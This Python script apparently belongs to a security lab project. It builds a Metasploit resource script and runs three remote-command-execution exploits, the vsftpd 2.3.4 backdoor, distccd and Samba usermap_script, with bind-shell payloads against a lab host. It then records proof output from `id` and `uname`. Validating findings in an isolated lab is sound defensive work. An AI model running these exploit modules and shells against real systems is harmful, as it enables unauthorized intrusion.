"""Controlled validation of selected lab findings with Metasploit.

Runs a fixed set of command-execution modules against the isolated lab target
from the scanner VM, where Metasploit is installed. Each module only runs
read-only commands (`id`, `uname -a`, `hostname`) through the session it opens;
no data is changed on the target. The result (validated / not validated) and the
captured command output are written to data/validation/ for the dashboard.

Only the authorized lab target may be validated. Run from the project root:
    .venv\\Scripts\\python.exe scripts\\run_validation.py 10.77.20.100
"""
from __future__ import annotations

import argparse
from datetime import datetime, timezone
import ipaddress
import json
from pathlib import Path
import re
import subprocess

ROOT = Path(__file__).resolve().parent.parent
OUTPUT_DIR = ROOT / "data" / "validation"
AUTHORIZED = [ipaddress.ip_network("10.77.20.0/24")]

SCANNER = "iaadmin@127.0.0.1"
SCANNER_PORT = "2224"
KEY_DIR = Path(r"D:\IA-Lab\Secrets\nessus-vm")
SSH_OPTIONS = [
    "-i", str(KEY_DIR / "id_ed25519"), "-o", "IdentitiesOnly=yes", "-o", "BatchMode=yes",
    "-o", "StrictHostKeyChecking=accept-new", "-o", "UserKnownHostsFile=" + str(KEY_DIR / "known_hosts"),
]
# A read-only proof command run inside the session the module opens.
PROOF = "id; uname -a; hostname"

# Each entry runs a Metasploit command-execution module against the target.
# Bind payloads are used (the target opens a listening port, the scanner connects
# to it) because pfSense blocks target-initiated traffic back to the scanner, so
# reverse payloads cannot call home. The scanner-to-target direction is allowed.
MODULES = [
    {"key": "vsftpd_234_backdoor", "module": "exploit/unix/ftp/vsftpd_234_backdoor",
     "port": 21, "protocol": "tcp", "service": "ftp", "cve": "CVE-2011-2523",
     "title": "vsftpd 2.3.4 smiley-face backdoor",
     # Target 1 is the backdoor command shell on 6200/TCP (a bind shell the scanner
     # connects to); target 0 would need a reverse meterpreter the firewall blocks.
     "setup": ["set RPORT 21", "set TARGET 1", "set PAYLOAD cmd/unix/interact"]},
    {"key": "distcc_exec", "module": "exploit/unix/misc/distcc_exec",
     "port": 3632, "protocol": "tcp", "service": "distccd", "cve": "CVE-2004-2687",
     "title": "distccd v1 remote command execution (CVE-2004-2687)",
     "setup": ["set RPORT 3632", "set PAYLOAD cmd/unix/bind_perl"]},
    {"key": "samba_usermap_script", "module": "exploit/multi/samba/usermap_script",
     "port": 445, "protocol": "tcp", "service": "samba", "cve": "CVE-2007-2447",
     "title": "Samba username map script command execution (CVE-2007-2447)",
     "setup": ["set RPORT 445", "set PAYLOAD cmd/unix/bind_perl"]},
]


def authorized(target: str) -> str:
    network = ipaddress.ip_network(target, strict=False)
    if network.num_addresses != 1 or not any(network.subnet_of(a) for a in AUTHORIZED if a.version == network.version):
        raise SystemExit(f"Refusing to validate {target}: not a single host in the authorized lab range.")
    return str(network.network_address)


def resource_script(target: str) -> str:
    """Build one msfconsole resource script that runs every module in turn."""
    lines = [
        "setg RHOSTS " + target, "setg ConsoleLogging false", "setg LogLevel 0",
        "setg VERBOSE false", "spool /tmp/msf-validation.spool",
    ]
    for index, mod in enumerate(MODULES):
        lines += [
            f"echo === BEGIN {mod['key']} ===",
            "use " + mod["module"],
            *mod.get("setup", []),
            f"set LPORT {5000 + index}",   # bind port the target opens (ignored by interact)
            "set RHOSTS " + target,
            "exploit -z",                 # run, open a session, background it
            "sleep 15",
            f"sessions -c \"{PROOF}\"",    # run the proof command on all live sessions
            "sleep 6",
            "sessions -K",                # close all sessions before the next module
            f"echo === END {mod['key']} ===",
        ]
    lines += ["spool off", "exit -y"]
    return "\n".join(lines) + "\n"


def parse_output(text: str) -> dict[str, dict]:
    """Read each module's block and decide validated from the proof output."""
    results = {}
    for mod in MODULES:
        block = ""
        start = text.find(f"=== BEGIN {mod['key']} ===")
        end = text.find(f"=== END {mod['key']} ===", start + 1)
        if start != -1 and end != -1:
            block = text[start:end]
        uid = re.search(r"uid=\d+\([^)]+\)[^\n]*", block)
        session_opened = "Command shell session" in block or "session" in block.lower() and uid
        root = bool(uid and "uid=0(" in uid.group(0))
        results[mod["key"]] = {
            "title": mod["title"], "module": mod["module"], "cve": mod.get("cve"),
            "port": mod["port"], "protocol": mod["protocol"], "service": mod["service"],
            "status": "validated" if uid else ("attempted" if session_opened else "not_validated"),
            # Confirmed remote code execution: root = Critical, lower privilege = High.
            "severity": ("CRITICAL" if root else "HIGH") if uid else None,
            "access": ("root" if root else "non-root user") if uid else None,
            "proof": uid.group(0).strip() if uid else None,
            "evidence": "\n".join(l for l in block.splitlines()
                                  if any(k in l for k in ("uid=", "Linux", "session", "metasploitable")))[:1500] or None,
        }
    return results


def run(command: list[str], timeout: int) -> str:
    result = subprocess.run(command, capture_output=True, text=True, timeout=timeout)
    return result.stdout + result.stderr


def main() -> int:
    cli = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    cli.add_argument("target", help="Authorized lab host, e.g. 10.77.20.100")
    cli.add_argument("--timeout", type=int, default=420)
    args = cli.parse_args()
    target = authorized(args.target)

    script = resource_script(target)
    remote_rc = "/tmp/validation.rc"
    # Write the resource script on the scanner VM, then run msfconsole with it.
    proc = subprocess.run(
        ["ssh", *SSH_OPTIONS, "-p", SCANNER_PORT, SCANNER,
         f"cat > {remote_rc} && sudo msfconsole -q -n -r {remote_rc}"],
        input=script, capture_output=True, text=True, timeout=args.timeout)
    output = proc.stdout + proc.stderr
    run(["ssh", *SSH_OPTIONS, "-p", SCANNER_PORT, SCANNER, f"sudo rm -f {remote_rc} /tmp/msf-validation.spool"], timeout=30)

    results = parse_output(output)
    stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
    record = {
        "schema_version": 1, "source": "metasploit",
        "target": target,
        "run_at": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        "tool": "Metasploit Framework (scanner VM)",
        "note": "Command-execution validation in the isolated lab. Proof command: " + PROOF,
        "results": list(results.values()),
    }
    OUTPUT_DIR.mkdir(parents=True, exist_ok=True)
    out = OUTPUT_DIR / f"validation-{target}-{stamp}.json"
    out.write_text(json.dumps(record, indent=2) + "\n", encoding="utf-8")
    raw = OUTPUT_DIR / f"validation-{target}-{stamp}.log"
    raw.write_text(output, encoding="utf-8")

    for item in record["results"]:
        print(f"  {item['status']:>13}  {item['title']}  {item.get('proof') or ''}")
    print(f"Saved {out.name}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
